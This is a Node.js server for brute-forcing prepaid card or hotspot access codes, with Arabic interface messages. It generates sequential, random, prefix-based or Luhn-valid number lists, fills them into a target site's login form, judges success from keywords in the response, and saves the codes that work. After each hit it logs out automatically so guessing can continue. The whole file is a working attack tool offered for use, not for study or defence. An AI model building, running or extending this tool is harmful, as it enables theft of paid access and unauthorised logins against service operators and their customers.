const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const axios = require('axios');
const cheerio = require('cheerio');
const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.use(express.json());

const isProduction = process.env.NODE_ENV === 'production';
const staticFolder = isProduction ? 'dist' : 'public';
app.use(express.static(staticFolder));

const RESULTS_FILE = path.join(__dirname, 'successful_cards.json');

function loadSavedCards() {
  try {
    if (fs.existsSync(RESULTS_FILE)) {
      return JSON.parse(fs.readFileSync(RESULTS_FILE, 'utf8'));
    }
  } catch (e) { /* ignore */ }
  return [];
}

function saveCard(cardData) {
  const cards = loadSavedCards();
  if (cards.some(c => c.card === cardData.card)) return;
  cards.push({ ...cardData, savedAt: new Date().toISOString() });
  fs.writeFileSync(RESULTS_FILE, JSON.stringify(cards, null, 2), 'utf8');
}

// ========== Card Generation Algorithms ==========
const ALGORITHMS = {
  sequential: {
    name: 'تسلسلي',
    generate: (start, count, digits) => {
      const cards = [];
      const startNum = parseInt(start) || 0;
      for (let i = 0; i < count; i++) {
        const num = (startNum + i).toString();
        cards.push(digits > 0 ? num.padStart(digits, '0') : num);
      }
      return cards;
    }
  },
  random: {
    name: 'عشوائي',
    generate: (start, count, digits) => {
      const cards = [];
      const seen = new Set();
      const d = parseInt(digits) || 10;
      const min = Math.pow(10, d - 1);
      const max = Math.pow(10, d) - 1;
      for (let i = 0; i < count; i++) {
        let num;
        do { num = Math.floor(Math.random() * (max - min) + min).toString(); }
        while (seen.has(num));
        seen.add(num);
        cards.push(num);
      }
      return cards;
    }
  },
  prefix_random: {
    name: 'بادئة + عشوائي',
    generate: (start, count, digits) => {
      const cards = [];
      const seen = new Set();
      const prefix = start || '262277';
      const d = parseInt(digits) || 10;
      const suffixLen = d - prefix.length;
      if (suffixLen < 1) return [];
      const min = Math.pow(10, suffixLen - 1);
      const max = Math.pow(10, suffixLen) - 1;
      for (let i = 0; i < count; i++) {
        let num;
        do { num = prefix + Math.floor(Math.random() * (max - min) + min).toString().padStart(suffixLen, '0'); }
        while (seen.has(num));
        seen.add(num);
        cards.push(num);
      }
      return cards;
    }
  },
  range_random: {
    name: 'نطاق عشوائي',
    generate: (start, count, digits) => {
      const cards = [];
      const seen = new Set();
      let min, max;
      if (start && start.includes('-')) {
        const parts = start.split('-');
        min = parseInt(parts[0]);
        max = parseInt(parts[1]);
      } else {
        const d = parseInt(digits) || 10;
        min = parseInt(start) || Math.pow(10, d - 1);
        max = min + 100000;
      }
      for (let i = 0; i < count; i++) {
        let num;
        do { num = Math.floor(Math.random() * (max - min) + min).toString(); }
        while (seen.has(num));
        seen.add(num);
        cards.push(num);
      }
      return cards;
    }
  },
  checksum_luhn: {
    name: 'Luhn checksum',
    generate: (start, count, digits) => {
      function luhnDigit(numStr) {
        let sum = 0;
        let alt = true;
        for (let i = numStr.length - 1; i >= 0; i--) {
          let d = parseInt(numStr[i]);
          if (alt) { d *= 2; if (d > 9) d -= 9; }
          sum += d;
          alt = !alt;
        }
        return (sum * 9) % 10;
      }
      const cards = [];
      const d = parseInt(digits) || 10;
      const startNum = parseInt(start) || 0;
      for (let i = 0; i < count; i++) {
        const base = (startNum + i).toString().padStart(d - 1, '0');
        const check = luhnDigit(base);
        cards.push(base + check);
      }
      return cards;
    }
  }
};

function generateCards(algorithm, start, count, digits) {
  const algo = ALGORITHMS[algorithm] || ALGORITHMS.sequential;
  return algo.generate(start, count, digits);
}

// ========== Form / Login Detection ==========
function extractForms(html, baseUrl) {
  const $ = cheerio.load(html);
  const forms = [];
  $('form').each((i, form) => {
    const $form = $(form);
    const action = $form.attr('action') || '';
    const method = ($form.attr('method') || 'get').toUpperCase();
    const fullAction = action.startsWith('http') ? action : new URL(action, baseUrl).href;
    const inputs = [];
    let hasPassword = false;
    $form.find('input, select, textarea, button').each((j, el) => {
      const $el = $(el);
      const type = $el.prop('tagName').toLowerCase() === 'select' ? 'select' :
                   $el.prop('tagName').toLowerCase() === 'textarea' ? 'textarea' :
                   $el.attr('type') || 'text';
      if (type === 'password') hasPassword = true;
      inputs.push({
        name: $el.attr('name') || '',
        type,
        value: $el.attr('value') || '',
        placeholder: $el.attr('placeholder') || '',
        id: $el.attr('id') || '',
        required: $el.attr('required') !== undefined
      });
    });
    forms.push({ action: fullAction, method, inputs, hasPassword, index: i });
  });
  forms.sort((a, b) => (b.hasPassword ? 1 : 0) - (a.hasPassword ? 1 : 0));
  return forms;
}

function guessFields(forms) {
  let usernameFields = [];
  let passwordFields = [];
  for (const form of forms) {
    for (const input of form.inputs) {
      const name = (input.name + ' ' + input.id + ' ' + input.placeholder).toLowerCase();
      if (input.type === 'password') passwordFields.push(input.name);
      else if (/user|email|login|name|phone|mobile|account|member/i.test(name)) usernameFields.push(input.name);
    }
    if (usernameFields.length === 0) {
      for (const input of form.inputs) {
        if (input.type === 'text' || input.type === 'tel' || input.type === 'email') {
          usernameFields.push(input.name);
          break;
        }
      }
    }
    if (passwordFields.length > 0) break;
  }
  return {
    usernameField: usernameFields[0] || '',
    passwordField: passwordFields[0] || '',
    possibleUsernameFields: [...new Set(usernameFields)],
    possiblePasswordFields: [...new Set(passwordFields)]
  };
}

function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

// ========== Network Connectivity ==========
async function checkConnectivity(targetUrl, retries = 2) {
  for (let attempt = 0; attempt <= retries; attempt++) {
    try {
      const start = Date.now();
      const resp = await axios.get(targetUrl, {
        timeout: 8000, maxRedirects: 3,
        headers: { 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36' },
        validateStatus: () => true
      });
      return { connected: true, ping: Date.now() - start, status: resp.status, attempt };
    } catch (err) {
      if (attempt < retries) await sleep(2000);
      else return { connected: false, error: err.code || err.message, attempt };
    }
  }
}

// ========== Response Analysis ==========
function extractResponseMessages($, bodyText) {
  const msgs = [];
  $('.message, .alert, .notification, .error, .success, .warning, .info, .msg, .status').each((i, el) => {
    const text = $(el).text().trim();
    if (text.length > 3 && text.length < 200) msgs.push(text);
  });
  $('[id*=message], [id*=error], [id*=alert], [id*=status], [id*=msg]').each((i, el) => {
    const text = $(el).text().trim();
    if (text.length > 3 && text.length < 200 && !msgs.includes(text)) msgs.push(text);
  });
  $('[class*=message], [class*=error], [class*=alert], [class*=status]').each((i, el) => {
    const text = $(el).text().trim();
    if (text.length > 3 && text.length < 200 && !msgs.includes(text)) msgs.push(text);
  });
  const lines = bodyText.split('\n').map(l => l.trim()).filter(l => l.length > 5 && l.length < 200);
  for (const line of lines.slice(0, 20)) {
    if (!msgs.includes(line) && /[أ-يa-zA-Z]/.test(line)) msgs.push(line);
  }
  return msgs.slice(0, 5);
}

function analyzeHtmlResponse(html, respUrl, originalUrl, successText) {
  if (!html) return { success: false, message: 'لم يتم استلام رد من الخادم' };
  try {
    const $ = cheerio.load(html);
    const bodyText = $('body').text().trim();
    const title = $('title').text().trim();
    const msgs = extractResponseMessages($, bodyText);
    const mainMsg = msgs[0] || '';

    const errorK = ['خطأ', 'خطاء', 'فشل', 'غير صحيح', 'غير صالحة', 'incorrect', 'invalid',
      'error', 'failed', 'wrong', 'not found', 'not valid', 'expired', 'منتهية', 'محظور',
      'ممنوع', 'مرفوض', 'sorry', 'denied', 'rejected', 'لم يتم', 'غير موجود', 'غير مسموح',
      'محاولة', 'غير صحيحة', 'غير متاح', 'لم تعد', 'انتهت', 'منتهي', 'لم يتم العثور'];
    const successK = ['مرحباً', 'مرحبا', 'أهلاً', 'أهلا', 'welcome', 'success',
      'successful', 'connected', 'dashboard', 'لوحة', 'main', 'home', 'logout', 'تسجيل خروج',
      'مرحبا بك', 'welcome back', 'profile', 'الملف', 'حسابي', 'my account', 'تم بنجاح',
      'تمت العملية', 'ناجح', 'تم الدخول', 'دخول ناجح'];

    const bLow = bodyText.toLowerCase();
    const hasError = errorK.some(k => bLow.includes(k));
    const hasSuccess = successK.some(k => bLow.includes(k));
    const urlChanged = respUrl !== originalUrl;
    const formStillThere = html.includes('<form') && (html.includes('password') || html.includes('كلمة المرور'));
    const noLoginForm = !html.includes('password') && !html.includes('كلمة المرور') && !html.includes('login') && !html.includes('تسجيل');

    if (successText) {
      const found = bLow.includes(successText.toLowerCase()) || title.toLowerCase().includes(successText.toLowerCase());
      return { success: found, message: found ? 'تم العثور على نص النجاح' : mainMsg || 'لم يتم العثور على نص النجاح' };
    }
    if (hasError && !hasSuccess) {
      const errorMsg = msgs.find(m => errorK.some(k => m.toLowerCase().includes(k))) || mainMsg || 'تم رفض الكرت';
      return { success: false, message: errorMsg };
    }
    if (hasSuccess && !hasError) {
      const successMsg = msgs.find(m => successK.some(k => m.toLowerCase().includes(k))) || mainMsg || 'تم تسجيل الدخول بنجاح';
      return { success: true, message: successMsg };
    }
    if (title && (title.includes('dashboard') || title.includes('home') || title.includes('لوحة') || title.includes('الرئيسية'))) {
      return { success: true, message: `تم الدخول - ${title}` };
    }
    if ($('.error, .alert-error, .alert-danger, .message-error, .fail').length > 0) {
      const elMsg = $('.error, .alert-error, .alert-danger, .fail').first().text().trim();
      return { success: false, message: elMsg || 'يوجد رسالة خطأ' };
    }
    if ($('#dashboard, .dashboard, .user-profile, .account-info, .logout, #logout, .success').length > 0) {
      return { success: true, message: 'تم الدخول - يوجد عناصر لوحة التحكم' };
    }
    if (hasError && hasSuccess) {
      return { success: false, message: mainMsg || 'توجد رسالة خطأ' };
    }
    return { success: false, message: mainMsg || (formStillThere ? 'نموذج الدخول لا يزال ظاهراً' : 'لا يمكن تأكيد النجاح') };
  } catch (e) {
    return { success: false, message: 'خطأ في تحليل الاستجابة' };
  }
}

function analyzeJsonResponse(jsonData) {
  try {
    const data = typeof jsonData === 'string' ? JSON.parse(jsonData) : jsonData;

    if (data.logged_in === 'yes' || data.logged_in === true) {
      return { success: true, message: data.message || 'تم تسجيل الدخول بنجاح', data };
    }

    if (data.error || data.error_orig) {
      const errMsg = data.error || data.error_orig || '';
      let cleanMsg = errMsg.replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/\s+/g, ' ').trim();

      if (cleanMsg.includes('not found') || cleanMsg.includes('غير موجود')) {
        return { success: false, message: cleanMsg, data };
      }
      if (cleanMsg.includes('expired') || cleanMsg.includes('منتهي') || cleanMsg.includes('انتهت')) {
        return { success: false, message: cleanMsg, data };
      }
      if (cleanMsg.includes('used') || cleanMsg.includes('مستخدم') || cleanMsg.includes('استخدم')) {
        return { success: false, message: cleanMsg, data };
      }
      if (cleanMsg.includes('invalid') || cleanMsg.includes('غير صحيح')) {
        return { success: false, message: cleanMsg, data };
      }
      return { success: false, message: cleanMsg || 'خطأ غير معروف', data };
    }

    if (data.status === 'success' || data.status === 'ok' || data.result === 'success') {
      return { success: true, message: data.message || 'تم بنجاح', data };
    }

    if (data.logged_in === 'no') {
      return { success: false, message: data.error || 'لم يتم تسجيل الدخول', data };
    }

    return { success: false, message: 'استجابة غير متوقعة', data };
  } catch (e) {
    return null;
  }
}

// ========== Card Testing ==========
async function testCardWithForm(cardNumber, config, session) {
  const { url, usernameField, passwordField, cardAs, successText, timeout } = config;
  try {
    const headers = buildHeaders(url, session.cookies);
    let targetForm = session.form;
    let submitData = null;

    if (!targetForm) {
      const pageResp = await axios.get(url, { timeout: timeout || 15000, maxRedirects: 5, headers, validateStatus: () => true });
      const html = typeof pageResp.data === 'string' ? pageResp.data : '';
      const forms = extractForms(html, url);
      if (forms.length === 0) return { success: false, error: 'no_form', message: 'لم يتم العثور على نموذج تسجيل دخول' };
      targetForm = forms[0];
      session.form = targetForm;
      session.cookies = pageResp.headers['set-cookie'] ? pageResp.headers['set-cookie'].join('; ') : session.cookies;
    }

    submitData = buildFormData(cardNumber, targetForm, config);
    const submitResp = await axios({
      method: targetForm.method,
      url: targetForm.action,
      data: new URLSearchParams(submitData).toString(),
      timeout: timeout || 15000, maxRedirects: 0,
      headers: { ...headers, 'Content-Type': 'application/x-www-form-urlencoded' },
      validateStatus: () => true
    });

    const rawResponse = { body: typeof submitResp.data === 'string' ? submitResp.data.slice(0, 5000) : JSON.stringify(submitResp.data).slice(0, 5000), status: submitResp.status, contentType: submitResp.headers['content-type'] || '' };
    const respHtml = typeof submitResp.data === 'string' ? submitResp.data : '';
    const respUrl = submitResp.request?.res?.responseUrl || targetForm.action;
    const jsonResult = analyzeJsonResponse(submitResp.data);
    if (jsonResult) return { ...jsonResult, responseUrl: respUrl, status: submitResp.status, rawResponse, redirectUrl: submitResp.headers['location'] || null };

    const analysis = analyzeHtmlResponse(respHtml, respUrl, url, successText);
    return { success: analysis.success, message: analysis.message, responseUrl: respUrl, status: submitResp.status, rawResponse, redirectUrl: submitResp.headers['location'] || null };
  } catch (err) {
    return handleNetworkError(err);
  }
}

async function testCardWithGet(cardNumber, config) {
  const { url, usernameField, passwordField, cardAs, extraParams, timeout, defaultUsername } = config;

  const params = new URLSearchParams();
  if (cardAs === 'both' || cardAs === 'username') {
    params.append(usernameField || 'username', cardNumber);
    if (passwordField) params.append(passwordField, '');
  }
  if (cardAs === 'password') {
    if (usernameField) params.append(usernameField, config.defaultUsername || '');
    params.append(passwordField || 'password', cardNumber);
  }
  if (cardAs === 'both') {
    params.append(usernameField || 'username', cardNumber);
    params.append(passwordField || 'password', cardNumber);
  }

  if (extraParams) {
    extraParams.split('&').filter(Boolean).forEach(pair => {
      const [k, v] = pair.split('=');
      if (k && !params.has(k)) params.append(k, v || '');
    });
  }

  const fullUrl = url + (url.includes('?') ? '&' : '?') + params.toString();

  try {
    const resp = await axios.get(fullUrl, {
      timeout: timeout || 15000, maxRedirects: 0,
      headers: { ...buildHeaders(url, ''), 'Referer': url },
      validateStatus: () => true
    });

    const rawResponse = { body: typeof resp.data === 'string' ? resp.data.slice(0, 5000) : JSON.stringify(resp.data).slice(0, 5000), status: resp.status, contentType: resp.headers['content-type'] || '' };

    const jsonResult = analyzeJsonResponse(resp.data);
    if (jsonResult) return { ...jsonResult, responseUrl: fullUrl, status: resp.status, rawResponse, redirectUrl: resp.headers['location'] || null };

    const respHtml = typeof resp.data === 'string' ? resp.data : '';
    const analysis = analyzeHtmlResponse(respHtml, fullUrl, url, config.successText);
    return { success: analysis.success, message: analysis.message, responseUrl: fullUrl, status: resp.status, rawResponse, redirectUrl: resp.headers['location'] || null };
  } catch (err) {
    return handleNetworkError(err);
  }
}

function buildHeaders(url, cookies) {
  return {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    'Accept-Language': 'ar,en-US;q=0.7,en;q=0.3',
    'Cookie': cookies || ''
  };
}

function buildFormData(cardNumber, form, config) {
  const { usernameField, passwordField, cardAs } = config;
  const data = {};
  for (const input of form.inputs) {
    if (input.type === 'hidden' || input.type === 'submit' || input.type === 'button' || input.type === 'image') {
      if (input.value) data[input.name] = input.value;
      continue;
    }
    if (input.type === 'password') { data[input.name] = cardNumber; continue; }
    if (input.name === usernameField || input.id === usernameField) { data[input.name] = cardNumber; continue; }
  }
  if (cardAs === 'both' || cardAs === 'password') {
    const pwField = passwordField || form.inputs.find(i => i.type === 'password')?.name;
    if (pwField && !data[pwField]) data[pwField] = cardNumber;
  }
  if (cardAs === 'both' || cardAs === 'username') {
    const userField = usernameField || form.inputs.find(i =>
      i.type !== 'password' && i.type !== 'hidden' && i.type !== 'submit' &&
      i.type !== 'button' && i.type !== 'image' && i.required)?.name ||
      form.inputs.find(i => i.type === 'text')?.name;
    if (userField && !data[userField]) data[userField] = cardNumber;
  }
  return data;
}

function handleNetworkError(err) {
  if (err.code === 'ECONNABORTED') return { success: false, message: 'انتهت مهلة الاتصال', error: 'timeout', networkError: true };
  if (err.code === 'ECONNREFUSED') return { success: false, message: 'تم رفض الاتصال - الجهاز غير متصل', error: 'refused', networkError: true };
  if (err.code === 'ENOTFOUND') return { success: false, message: 'لا يمكن الوصول للرابط - الجهاز غير متصل', error: 'dns', networkError: true };
  if (err.code === 'ETIMEDOUT') return { success: false, message: 'انتهت مهلة الاتصال بالخادم', error: 'timeout', networkError: true };
  return { success: false, message: err.message, error: err.message };
}

async function warmupSession(url) {
  try {
    const resp = await axios.get(url, {
      timeout: 15000, maxRedirects: 5,
      headers: buildHeaders(url, ''),
      validateStatus: () => true
    });
    const html = typeof resp.data === 'string' ? resp.data : '';
    const forms = extractForms(html, url);
    const cookies = resp.headers['set-cookie'] ? resp.headers['set-cookie'].join('; ') : '';
    return { cookies, form: forms.find(f => f.hasPassword) || forms[0] || null, warm: true };
  } catch {
    return { cookies: '', form: null, warm: false };
  }
}

// ========== Socket.IO Handlers ==========
io.on('connection', (socket) => {
  console.log('Client connected:', socket.id);

  socket.on('detect-form', async (data) => {
    try {
      const resp = await axios.get(data.url, {
        timeout: 15000,
        headers: buildHeaders(data.url, '')
      });
      const forms = extractForms(resp.data, data.url);
      const guessed = guessFields(forms);
      socket.emit('form-detected', { forms, ...guessed, detectedFields: forms.length > 0 ? forms[0].inputs.length : 0 });
    } catch (err) {
      socket.emit('form-detected', { error: err.message, forms: [] });
    }
  });

  socket.on('check-network', async (data) => {
    const result = await checkConnectivity(data.url);
    socket.emit('network-status', result);
  });

  let abortController = null;

  socket.on('start-test', async (data) => {
    abortController = { aborted: false };
    const { start, count, digits, url, usernameField, passwordField, cardAs, successText, delayMs, algorithm, extraParams, defaultUsername, logoutUrl } = data;
    const cards = generateCards(algorithm || 'sequential', start, count, parseInt(digits) || 10);
    let successCount = 0, failCount = 0;
    const session = { cookies: '', form: null };
    const useGetMethod = data.useGetMethod === true || url.includes('?');

    socket.emit('log', { type: 'info', text: '🔄 جاري تجهيز الاتصال...' });
    const wu = await warmupSession(url);
    if (wu.warm) {
      session.cookies = wu.cookies;
      session.form = wu.form;
      socket.emit('log', { type: 'success', text: `✅ تم تجهيز الاتصال` });
    } else {
      socket.emit('log', { type: 'info', text: '⚠️ تم تجهيز الاتصال الأساسي' });
    }

    const algoName = ALGORITHMS[algorithm]?.name || 'تسلسلي';
    socket.emit('log', { type: 'info', text: `🚀 بدء: ${cards.length} كرت، خوارزمية: ${algoName}${start ? `، البداية: ${start}` : ''}` });
    socket.emit('log', { type: 'info', text: `🔗 ${url}` });
    socket.emit('log', { type: 'info', text: `⏱ الفاصل: ${(delayMs / 1000).toFixed(0)}ث` });
    socket.emit('log', { type: 'info', text: `────────────────────────────────────` });

    const smartDelay = Math.max(1000, (delayMs || 5000));
    let testedCount = 0;

    // Parse logout URL from extraParams if present
    if (!logoutUrl) logoutUrl = '';
    if (!logoutUrl && extraParams) {
      // Try to extract from extraParams: if domain=XXX, build logout URL
      const domainMatch = extraParams.match(/domain=([^&]+)/);
      const varMatch = extraParams.match(/var=([^&]+)/);
      if (domainMatch || varMatch) {
        logoutUrl = 'http://www.h.net/logout?erase-cookie=yes' +
          (varMatch ? '&var=' + encodeURIComponent(varMatch[1]) : '') +
          (domainMatch ? '&domain=' + encodeURIComponent(domainMatch[1]) : '');
      }
    }

    for (let i = 0; i < cards.length; i++) {
      if (abortController.aborted) break;

      // Pause check
      while (abortController.paused && !abortController.aborted) {
        socket.emit('log', { type: 'warn', text: '⏸ متوقف مؤقتاً...' });
        await sleep(2000);
      }
      if (abortController.aborted) break;

      const card = cards[i];
      testedCount++;

      socket.emit('log', { type: 'info', text: `📡 فحص الشبكة...` });
      const netCheck = await checkConnectivity(url);

      if (!netCheck.connected) {
        socket.emit('card-result', {
          index: testedCount, card, success: false,
          message: `غير متصل: ${netCheck.error || ''}`, time: new Date().toLocaleTimeString('ar-SA'), skipped: true
        });
        socket.emit('progress', { current: testedCount, total: cards.length, successCount, failCount });
        let reconnected = false;
        for (let w = 0; w < 10 && !abortController.aborted; w++) { await sleep(1000); const c = await checkConnectivity(url); if (c.connected) { reconnected = true; break; } }
        if (!reconnected && !abortController.aborted) {
          for (let w = 0; w < 30 && !abortController.aborted; w++) { await sleep(1000); const c = await checkConnectivity(url); if (c.connected) { reconnected = true; break; } }
        }
        if (!reconnected || abortController.aborted) {
          if (!abortController.aborted) socket.emit('log', { type: 'error', text: '❌ تعذر استعادة الاتصال. إلغاء المهمة.' });
          abortController.aborted = true;
          break;
        }
        socket.emit('log', { type: 'success', text: '✅ تم استعادة الاتصال' });
        continue;
      }

      let result;
      if (useGetMethod) {
        result = await testCardWithGet(card, { url, usernameField, passwordField, cardAs, extraParams, defaultUsername, successText });
      } else if (session.form) {
        result = await testCardWithForm(card, { url, usernameField, passwordField, cardAs, successText }, session);
      } else {
        result = await testCardWithGet(card, { url, usernameField, passwordField, cardAs, extraParams, defaultUsername, successText });
      }

      if (result.networkError) {
        const retryResult = await (useGetMethod
          ? testCardWithGet(card, { url, usernameField, passwordField, cardAs, extraParams, defaultUsername, successText })
          : testCardWithForm(card, { url, usernameField, passwordField, cardAs, successText }, session));
        if (retryResult.success) { result.success = true; result.message = retryResult.message; }
        else if (retryResult.message && !retryResult.networkError) result = retryResult;
      }

      const entry = {
        index: testedCount, card, success: result.success,
        message: result.message || null, error: result.error || null,
        responseUrl: result.responseUrl || null, status: result.status || null,
        time: new Date().toLocaleTimeString('ar-SA'),
        rawResponse: result.rawResponse || null,
        redirectUrl: result.redirectUrl || null
      };

      if (result.success) {
        successCount++;
        const saved = loadSavedCards();
        if (!saved.some(c => c.card === card)) {
          saveCard({ card, url, usernameField, passwordField, cardAs, successText, algorithm });
          socket.emit('log', { type: 'success', text: `💾 تم حفظ ${card}` });
        }

        // Auto logout after successful login
        if (logoutUrl && !abortController.aborted) {
          socket.emit('log', { type: 'info', text: `🚪 تسجيل خروج للاستمرار...` });
          try {
            await axios.get(logoutUrl, {
              timeout: 10000, maxRedirects: 0,
              headers: buildHeaders(logoutUrl, ''),
              validateStatus: () => true
            });
            socket.emit('log', { type: 'success', text: `✅ تم تسجيل الخروج` });
          } catch (e) {
            socket.emit('log', { type: 'warn', text: `⚠️ فشل تسجيل الخروج: ${e.message}` });
          }
          // Wait a moment after logout
          await sleep(1000);
        }
      } else { failCount++; }

      socket.emit('card-result', entry);
      socket.emit('progress', { current: testedCount, total: cards.length, successCount, failCount });

      if (i < cards.length - 1 && !abortController.aborted) {
        const ad = result.success ? Math.max(smartDelay, 5000) : smartDelay;
        for (let w = 0; w < Math.floor(ad / 1000) && !abortController.aborted; w++) {
          // Check pause during delay
          while (abortController.paused && !abortController.aborted) {
            socket.emit('log', { type: 'warn', text: '⏸ متوقف مؤقتاً...' });
            await sleep(2000);
          }
          if (abortController.aborted) break;
          await sleep(1000);
        }
      }
    }

    socket.emit('test-complete', { totalCards: testedCount, successCount, failCount });
    abortController = null;
  });

  socket.on('abort-test', () => {
    if (abortController) abortController.aborted = true;
  });

  socket.on('pause-test', () => {
    if (abortController) abortController.paused = true;
  });

  socket.on('resume-test', () => {
    if (abortController) abortController.paused = false;
  });

  socket.on('get-saved-cards', () => {
    socket.emit('saved-cards', loadSavedCards());
  });

  socket.on('delete-saved-card', (data) => {
    const cards = loadSavedCards();
    if (data.index !== undefined && cards[data.index]) {
      cards.splice(data.index, 1);
      fs.writeFileSync(RESULTS_FILE, JSON.stringify(cards, null, 2), 'utf8');
      socket.emit('saved-cards', cards);
    }
  });

  // ========== Manual Single Card Test (Dev Tool) ==========
  socket.on('preview-cards', (data) => {
    const { algorithm, start, count, digits } = data;
    const cards = generateCards(algorithm || 'prefix_random', start, count || 20, parseInt(digits) || 10);
    const algoName = ALGORITHMS[algorithm]?.name || 'غير معروفة';
    socket.emit('preview-cards-result', { cards: cards.slice(0, 20), total: cards.length, algoName });
  });

  socket.on('manual-test', async (data) => {
    const { card, url, usernameField, passwordField, cardAs, extraParams, useGetMethod, defaultUsername, followRedirects, timeout, customHeaders } = data;
    const startTime = Date.now();

    try {
      const params = new URLSearchParams();
      if (cardAs === 'both' || cardAs === 'username') {
        params.append(usernameField || 'username', card);
        if (passwordField) params.append(passwordField, '');
      }
      if (cardAs === 'password') {
        if (usernameField) params.append(usernameField, defaultUsername || '');
        params.append(passwordField || 'password', card);
      }
      if (cardAs === 'both') {
        params.append(usernameField || 'username', card);
        params.append(passwordField || 'password', card);
      }
      if (extraParams) {
        extraParams.split('&').filter(Boolean).forEach(pair => {
          const [k, v] = pair.split('=');
          if (k && !params.has(k)) params.append(k, v || '');
        });
      }

      const fullUrl = url + (url.includes('?') ? '&' : '?') + params.toString();
      const t0 = Date.now();
      let resp;
      let error = null;

      try {
        const headers = { ...buildHeaders(url, ''), 'Referer': url };
        if (customHeaders) {
          customHeaders.split('\n').filter(Boolean).forEach(line => {
            const idx = line.indexOf(':');
            if (idx > 0) headers[line.slice(0, idx).trim()] = line.slice(idx + 1).trim();
          });
        }
        resp = await axios.get(fullUrl, {
          timeout: timeout || 15000,
          maxRedirects: followRedirects ? 5 : 0,
          headers,
          validateStatus: () => true,
          responseType: 'text'
        });
      } catch (err) {
        error = { code: err.code, message: err.message };
      }

      const elapsed = Date.now() - startTime;
      const respHeaders = resp ? Object.entries(resp.headers || {}).map(([k, v]) => ({ key: k, value: Array.isArray(v) ? v.join(', ') : String(v) })) : [];
      const reqHeaders = [{ key: 'User-Agent', value: 'Mozilla/5.0...' }, { key: 'Referer', value: url }];

      let analysis = null;
      let rawBody = '';
      if (resp) {
        rawBody = typeof resp.data === 'string' ? resp.data.slice(0, 10000) : JSON.stringify(resp.data).slice(0, 10000);
        const jsonResult = analyzeJsonResponse(resp.data);
        if (jsonResult) {
          analysis = { type: 'json', success: jsonResult.success, message: jsonResult.message, data: jsonResult.data };
        } else {
          const html = typeof resp.data === 'string' ? resp.data : '';
          const htmlResult = analyzeHtmlResponse(html, fullUrl, url, data.successText);
          analysis = { type: 'html', success: htmlResult.success, message: htmlResult.message };
        }
      }

      socket.emit('manual-test-result', {
        card, fullUrl, elapsed,
        status: resp ? resp.status : null,
        statusText: resp ? resp.statusText : null,
        responseHeaders: respHeaders,
        requestHeaders: reqHeaders,
        rawBody,
        redirectUrl: resp ? (resp.headers['location'] || null) : null,
        contentType: resp ? (resp.headers['content-type'] || '') : '',
        contentLength: rawBody.length,
        analysis,
        error,
        config: { useGetMethod, followRedirects, timeout, cardAs, extraParams, defaultUsername }
      });
    } catch (err) {
      socket.emit('manual-test-result', { error: { code: 'FATAL', message: err.message }, elapsed: Date.now() - startTime });
    }
  });
});

const os = require('os');
const PORT = process.env.PORT || 3000;

function getLocalIPAddress() {
  const interfaces = os.networkInterfaces();
  for (const iface of Object.values(interfaces)) {
    for (const alias of iface) {
      if (alias.family === 'IPv4' && !alias.internal) {
        return alias.address;
      }
    }
  }
  return 'localhost';
}

server.listen(PORT, '0.0.0.0', () => {
  const localIP = getLocalIPAddress();
  console.log(`🚀 Server available at:`);
  console.log(`   - Local: http://localhost:${PORT}`);
  console.log(`   - Network: http://${localIP}:${PORT}`);
});
